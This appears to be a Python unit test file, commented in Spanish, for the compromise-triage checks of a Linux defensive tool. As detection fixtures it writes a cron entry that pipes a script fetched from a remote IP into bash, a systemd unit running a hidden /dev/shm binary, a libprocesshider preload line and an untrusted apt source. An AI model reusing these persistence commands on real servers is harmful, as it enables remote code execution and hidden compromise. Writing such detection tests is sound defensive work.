"""rc7 · triaje del día 0: ¿ya está comprometido este servidor? Lo que un ataque deja, sin depender de ninguna línea
base; lo que encuentra nunca se aprende como normal (punto 4 de Mauricio: un servidor recién abierto, como el señuelo,
puede llevar ya dentro al bot cuando Arx llega)."""
import os

os.environ["ARX_LANG"] = "es"

import shutil  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx.modules import baseline, sensors, triage  # noqa: E402


class Base(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        old = {k: os.environ.get(k) for k in ("ARX_STATE_DIR", "ARX_CONFIG_DIR")}
        os.environ["ARX_STATE_DIR"] = os.path.join(self.d, "state")
        os.environ["ARX_CONFIG_DIR"] = os.path.join(self.d, "cfg")
        self.addCleanup(lambda: [os.environ.__setitem__(k, v) if v is not None else os.environ.pop(k, None)
                                 for k, v in old.items()])

    def write(self, rel, text, mode=0o644):
        path = os.path.join(self.d, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as f:
            f.write(text)
        os.chmod(path, mode)
        return path


class Processes(Base):
    def test_a_program_from_tmp_is_named_once(self):
        proc = os.path.join(self.d, "proc")
        for pid, exe in (("101", "/var/tmp/.update-logs/Update"), ("102", "/var/tmp/.update-logs/Update"),
                         ("103", "/usr/sbin/sshd"), ("104", "/dev/shm/gogu")):
            os.makedirs(os.path.join(proc, pid))
            os.symlink(exe, os.path.join(proc, pid, "exe"))
        with mock.patch.object(sensors, "detect_fileless", lambda root: []), \
                mock.patch.object(sensors, "detect_miners", lambda proc_root: []):
            out = triage.processes(proc)
        self.assertEqual(sorted(f["target"]["exe"] for f in out), ["/dev/shm/gogu", "/var/tmp/.update-logs/Update"])
        self.assertTrue(all(f["sev"] == "high" and f["check"] == "processes" for f in out))

    def test_a_miner_only_by_cpu_waits_for_the_guard(self):
        miners = [{"sev": "crit", "kind": "cryptominer", "detail": "xmrig", "target": {"exe": "/tmp/xmrig"}},
                  {"sev": "med", "kind": "cryptominer", "detail": "cpu", "target": {"heuristic": True}}]
        with mock.patch.object(sensors, "detect_fileless", lambda root: []), \
                mock.patch.object(sensors, "detect_miners", lambda proc_root: miners):
            out = triage.processes(os.path.join(self.d, "noproc"))
        self.assertEqual([f["detail"] for f in out], ["xmrig"])


class Persistence(Base):
    def test_what_a_bot_leaves_is_found_and_normal_config_is_not(self):
        groups = {
            "cron_spool": [self.write("spool/test", "*/30 * * * * curl -s 195.24.237.240/.x/black3 | bash\n")],
            "cron": [self.write("cron.d/backup", "0 3 * * * root /usr/local/bin/backup\n")],
            "systemd": [self.write("system/x.service", "[Service]\nExecStart=/dev/shm/.k -d\n"),
                        self.write("system/web.service", "[Service]\nExecStart=/usr/bin/nginx\n")],
            "ld_preload": [self.write("ld.so.preload", "/lib/x86_64-linux-gnu/libprocesshider.so\n")],
            "apt_sources": [self.write("sources.list", "deb [trusted=yes] http://evil.example/ stable main\n")],
        }
        out = triage.persistence(groups)
        got = {(f["target"]["file"], f["sev"]) for f in out}
        self.assertEqual(got, {("cron_spool", "crit"), ("systemd", "crit"), ("ld_preload", "high"),
                               ("apt_sources", "high")})

    def test_a_fifo_never_hangs_the_check(self):
        fifo = os.path.join(self.d, "fifo")
        os.mkfifo(fifo)
        self.assertEqual(triage.persistence({"cron": [fifo]}), [])


class Accounts(Base):
    def test_empty_passwords_and_fresh_keys(self):
        shadow = self.write("shadow", "root:$6$x:1:0:::::\ntest::19000:0:::::\n", 0o600)
        with mock.patch.object(sensors, "detect_uid0_accounts", lambda: []), \
                mock.patch.object(triage.glob, "glob", lambda pat: []):
            out = triage.accounts(shadow=shadow)
        self.assertEqual([(f["sev"], f["target"]["user"]) for f in out], [("high", "test")])


class Kernel(Base):
    def test_a_taint_no_module_explains_is_something_hiding(self):
        proc = os.path.join(self.d, "proc")
        self.write("proc/sys/kernel/tainted", str((1 << 12) | (1 << 13)))
        self.write("proc/modules", "ext4 1 0 - Live 0x0\n")
        with mock.patch.object(sensors, "detect_kernel_modules", lambda proc_root, sys_root: []):
            out = triage.kernel(proc, os.path.join(self.d, "sys"))
        self.assertEqual([(f["sev"], f["target"]["taint"]) for f in out], [("crit", 12288)])
        self.write("proc/modules", "ext4 1 0 - Live 0x0\nvboxdrv 1 0 - Live 0x0 (OE)\n")
        with mock.patch.object(sensors, "detect_kernel_modules", lambda proc_root, sys_root: []):
            out = triage.kernel(proc, os.path.join(self.d, "sys"))
        self.assertEqual([f["sev"] for f in out], ["high"])   # lo explica un módulo visible: se dice, no es oculto

    def test_a_clean_kernel_says_nothing(self):
        self.write("proc/sys/kernel/tainted", "0")
        with mock.patch.object(sensors, "detect_kernel_modules", lambda proc_root, sys_root: []):
            self.assertEqual(triage.kernel(os.path.join(self.d, "proc"), os.path.join(self.d, "sys")), [])


class Results(Base):
    def test_one_failing_check_does_not_hide_the_others_and_nothing_flagged_is_ever_learned(self):
        boom = lambda: 1 / 0   # noqa: E731
        bot = lambda: [triage._f("processes", "high", "executables", "x", "y", exe="/var/tmp/.u/Update")]  # noqa: E731
        weak = lambda: [triage._f("accounts", "med", "integrity", "x", "y", path="/root/.ssh/authorized_keys")]  # noqa: E731
        with mock.patch.object(triage, "CHECKS", (("processes", bot), ("network", boom), ("accounts", weak))):
            out = triage.run_checks()
        self.assertEqual([f["sev"] for f in out], ["high", "med", "info"])
        self.assertEqual(triage.flagged(), ({"/var/tmp/.u/Update"}, set()))   # lo grave; lo de revisar, no
        self.assertIn("/var/tmp/.u/Update", baseline._attacker_marks()[2])   # el aprendizaje lo ve
        snap = {"sets": {"executables": ["/opt/.u/Update", "/usr/bin/curl"], "login_users": []}}
        with mock.patch.object(triage, "flagged", lambda: ({"/opt/.u/Update"}, set())):
            clean, left = baseline.clean_sample(snap)
        self.assertEqual((clean["sets"]["executables"], left), (["/usr/bin/curl"], ["/opt/.u/Update"]))

    def test_it_needs_root(self):
        with mock.patch.object(triage.os, "geteuid", lambda: 1000):
            self.assertEqual(triage.run_cli(), 2)

    def test_json_is_only_json_and_every_check_has_a_name(self):
        import io
        import json
        from contextlib import redirect_stdout
        found = [{"check": "rootkits", "sev": "crit", "kind": "rootkit_process", "detail": "x"}]
        for as_json in (True, False):
            buf = io.StringIO()
            with mock.patch.object(triage.os, "geteuid", lambda: 0), \
                    mock.patch.object(triage, "run_checks", lambda: found), redirect_stdout(buf):
                self.assertEqual(triage.run_cli(as_json=as_json), 2)
            if as_json:
                self.assertEqual(json.loads(buf.getvalue()), found)   # nada antes ni después del JSON
        self.assertEqual(set(triage.NAMES), {n for n, _fn in triage.CHECKS})


class Speed(Base):
    def test_the_persistence_check_reads_little(self):
        groups = {"cron": [self.write(f"cron.d/f{i}", "0 3 * * * root /bin/true\n") for i in range(200)]}
        t0 = time.monotonic()
        triage.persistence(groups)
        self.assertLess(time.monotonic() - t0, 2.0)


if __name__ == "__main__":
    unittest.main()
